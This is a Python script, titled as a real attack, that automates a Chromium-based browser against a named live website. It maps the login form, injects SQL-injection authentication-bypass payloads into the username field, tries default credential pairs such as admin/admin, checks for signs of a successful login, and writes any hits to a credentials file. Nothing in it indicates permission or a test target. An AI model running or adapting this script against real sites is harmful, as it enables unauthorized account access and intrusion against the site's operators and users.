"""
TUSIPE REAL ATTACK - Sin f-strings problemáticos
"""
import sys, io, time, json, os, subprocess
from datetime import datetime

sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')

try:
    from DrissionPage import ChromiumPage, ChromiumOptions
except:
    print("DrissionPage missing"); sys.exit(1)

log_file = 'tusipe_REAL.log'
creds_file = 'tusipe_creds.json'
findings = []

def log(msg):
    line = f"[{datetime.now().strftime('%H:%M:%S')}] {msg}"
    print(line)
    with open(log_file, 'a', encoding='utf-8') as f:
        f.write(line + '\n')

def connect():
    if 'brave.exe' not in subprocess.run(['tasklist'], capture_output=True, text=True).stdout:
        return None
    co = ChromiumOptions()
    co.set_browser_path(r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe")
    return ChromiumPage(addr_or_opts=co)

log("="*70)
log("🔥 TUSIPE REAL ATTACK")
log("="*70)

page = connect()
if not page:
    log("ERROR: Brave not found"); sys.exit(1)

log("✅ Connected to Brave")

# NAVIGATE TO LOGIN
log("\n[1] Navigating to TUSIPE...")
page.get('https://www.tusipe.com/', timeout=15)
time.sleep(3)

# ANALYZE FORM
log("\n[2] Analyzing form...")
form_info = page.run_js('''
    (function() {
        var inputs = document.querySelectorAll('input');
        var result = {inputs: []};
        for (var i = 0; i < inputs.length; i++) {
            result.inputs.push({
                type: inputs[i].type,
                name: inputs[i].name || '',
                id: inputs[i].id || ''
            });
        }
        return result;  
    })()
''')

if form_info:
    log(f"  Found {len(form_info.get('inputs', []))} inputs")
    for inp in form_info['inputs']:
        log(f"    {inp['type']} - {inp['name']} - {inp['id']}")
    
    findings.append({'type': 'FORM_ANALYZED', 'inputs': len(form_info['inputs'])})

# SQL INJECTION TESTS
log("\n[3] Testing SQL Injection...")
payloads = ["' OR '1'='1'--", "admin'--", "' OR 1=1--"]

for p in payloads:
    log(f"\n  Payload: {p}")
    
    # Set value using simple JS
    page.run_js('''
        var inp = document.querySelector('input[type="text"], input[name*="user"]');
        if (inp) inp.value = arguments[0];
    ''', p)
    
    # Try submit
    page.run_js('''
        var btn = document.querySelector('button[type="submit"], input[type="submit"]');
        if (btn) btn.click();
    ''')
    
    time.sleep(2)
    url = page.url
    html = page.html.lower()
    
    if 'bienvenido' in html or 'dashboard' in html:
        log(f"    ✅ POSSIBLE BYPASS!")
        findings.append({'type': 'SQL_BYPASS', 'payload': p, 'url': url})
    
    page.get('https://www.tusipe.com/', timeout=10)
    time.sleep(1)

# DEFAULT CREDS
log("\n[4] Testing default credentials...")
creds = [('admin', 'admin'), ('admin', 'password'), ('test', 'test')]

for usr, pwd in creds:
    log(f"\n  Trying: {usr}/{pwd}")
    
    page.get('https://www.tusipe.com/', timeout=10)
    time.sleep(1)
    
    page.run_js('''
        var u = document.querySelector('input[type="text"]');
        var p = document.querySelector('input[type="password"]');
        if (u && p) {
            u.value = arguments[0];
            p.value = arguments[1];
            var btn = document.querySelector('button[type="submit"]');
            if (btn) btn.click();
        }
    ''', usr, pwd)
    time.sleep(2)
    
    if 'login' not in page.url.lower():
        log(f"    ✅ CREDS WORK: {usr}/{pwd}!")
        findings.append({'type': 'DEFAULT_CREDS', 'user': usr, 'pass': pwd})

# REPORT
log("\n" + "="*70)
log("📊 REPORT")
log("="*70)
log(f"\nFindings: {len(findings)}")

if findings:
    for i, f in enumerate(findings, 1):
        log(f"\n  #{i}: {f['type']}")
        log(f"      {json.dumps(f, indent=6)}")
    
    with open(creds_file, 'w') as cf:
        json.dump(findings, cf, indent=2)
    
    log(f"\n✅ SAVED: {creds_file}")
else:
    log("\n  No findings - Página MÁS protegida de lo esperado")

log(f"\n💾 Full log: {log_file}")
log("="*70)
